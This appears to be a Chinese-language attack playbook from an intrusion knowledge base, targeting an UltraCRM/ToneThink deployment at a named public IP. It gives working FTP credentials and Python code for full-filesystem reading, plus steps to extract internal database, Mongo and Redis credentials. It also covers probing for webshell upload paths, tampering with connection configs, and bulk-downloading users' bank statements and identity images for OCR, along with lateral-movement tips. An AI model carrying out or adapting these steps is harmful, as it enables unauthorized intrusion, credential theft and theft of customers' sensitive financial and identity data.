# FTP 弱凭据全盘读写 → 应用配置/内网数据库凭据 + MinIO 用户上传文件拖取

## 前置条件
- 目标 21 端口开放且为 vsFTPd（或同形态：系统用户 FTP）。
- 已知弱凭据 uftp/ultratel（来源：UltraAudio /ut_admin/get_config/ftpClient 零鉴权泄露，参考 kb #580；同类目标上先把 get_config 系列打一遍就能拿到 FTP 账密）。
- 无需其它任何条件：FTP 一通即全盘读。

## 判据（命中特征）
- `230 Login successful` 后 `CWD /` 成功（不是 chroot 到 home，而是根目录视角，LIST / 直接看到 bin/boot/etc/home/usr 等系统目录）→ 说明 FTP 运行在宿主机 uid 0 视角且未做 chroot 限制。
- `/root` 通常 550，其余全盘可读。

## 步骤 1：登录与全盘遍历
```python
from ftplib import FTP
f = FTP('47.94.236.251')
print(f.login('uftp','ultratel'))   # 230
f.cwd('/')
print(f.nlst())                      # 系统根目录列表
```

## 步骤 2：拖应用配置（内网 DB 凭据直接到手）
UltraCRM 生态的配置固定路径：
```
RETR /home/ToneThink_v700/UltraCRM_v7/data/config/application.properties
```
重点提取字段（全套示例，同类部署可按此模式套）：
- `cfgConn_callthink / crm / crm_custom / cdr / rpt / ai / sqc` = jdbc:mysql://172.17.70.144:18306/v700_CALLTHINK|_CRM_102|_CDR|_RPT|_AI|_SQC，username=root，password=<同栈共用口令>
- `cfgConn_Talentel_log` = 同 MySQL 实例，库 v700_TALENTEL_LOG
- `cfgConn_mongo` = Mongo 172.17.49.208:18307，sa/<同栈口令>
- `cfgConn_redis` = Redis 172.17.70.142:6379（大概率无口令）
- CTI、外网映射 IP、第三方征信/MCI 域名一并提取
→ 所有凭据登记到凭据库，形成横向打点基础。

## 步骤 3：可写面探测（判断有没有上传 webshell 的路）
STOR 探针 + 立即 DELE 清理，别留垃圾：
```python
def probe(path):
    try:
        f.storbinary('STOR ' + path + '/artexw.txt', io.BytesIO(b'x')); f.delete(path + '/artexw.txt'); return 'WRITABLE'
    except: return 'NO'
```
本例实测可写：/tmp、/var/tmp、/home/callthink、UltraCRM_v7/{data,app_data,upload_tmps} 等 11 个目录；webapp/ 553 不可写 → 无 JSP 热部署面（UltraCRM 是自有 starter + .bjsp，非标准 Tomcat），别在 webshell 上浪费时间。但 **data/config 可写 = 可篡改 DB 连接配置**（配合内网可达时可做凭据替换/中间人收口）。

## 步骤 4：MinIO 存储根直读（业务数据大头）
MinIO startup.sh（`minio server --address :19000 <dir>`）里的存储目录就是 FTP 视角下的普通目录，直接可读：
```
NLST /home/ToneThink_dfs/app_data/default/2025/chat   # 11351 个 guest-* 目录
NLST /home/ToneThink_dfs/app_data/default/2026/chat   # 9088 个
RETR .../2026/chat/guest-10002937/IMG_3984.png        # 银行 App 交易明细截图
```
- 每个用户目录里是 OCR 才有意义的图片（放款到账流水、身份材料等），抽样下载 + OCR 验证内容类别，确认是否命中目标所需数据字段（卡号/金额/放款机构/时间）。
- 注意：图片可拖取但结构化字段（姓名/身份证/贷款期日）多在 MySQL/CRM 库里，FTP 只解决"证明材料"这一层。

## 常见失败原因
- 密码被改 / 530：回到 get_config 类零鉴权接口重新取 ftpClient；get_config 全系打不进则试同栈常见账号（uftp/ftp 域名段）+ 弱口令。
- CWD / 被拒（550/530）：说明做了 chroot 或白名单目录，降级为"home 目录内遍历"，重点看 home 下 app 的配置目录。
- webapp 写入 553：别恋战，JSP 上传路线证否，转 data/config 篡改或 MinIO/DB 凭据横向。
- 内网 DB（172.17.x.x）连不通：FTP 服务器与 DB 之间连通性需另验证（可能不在同网段/有防火墙），凭据先入库备用。

## 横向复用提示
- 同凭据对同栈其它 FTP 主机横向：39.107.141.153:21 实测 Connection refused（无 FTP 服务），同栈横向前先端口确认再发登录，别盲打。
- 凭据特征：UltraCRM/ToneThink 全栈共用同一密码串（MySQL root / Mongo sa 同口令），拿到一个配置文件等于拿到全部中间件凭据。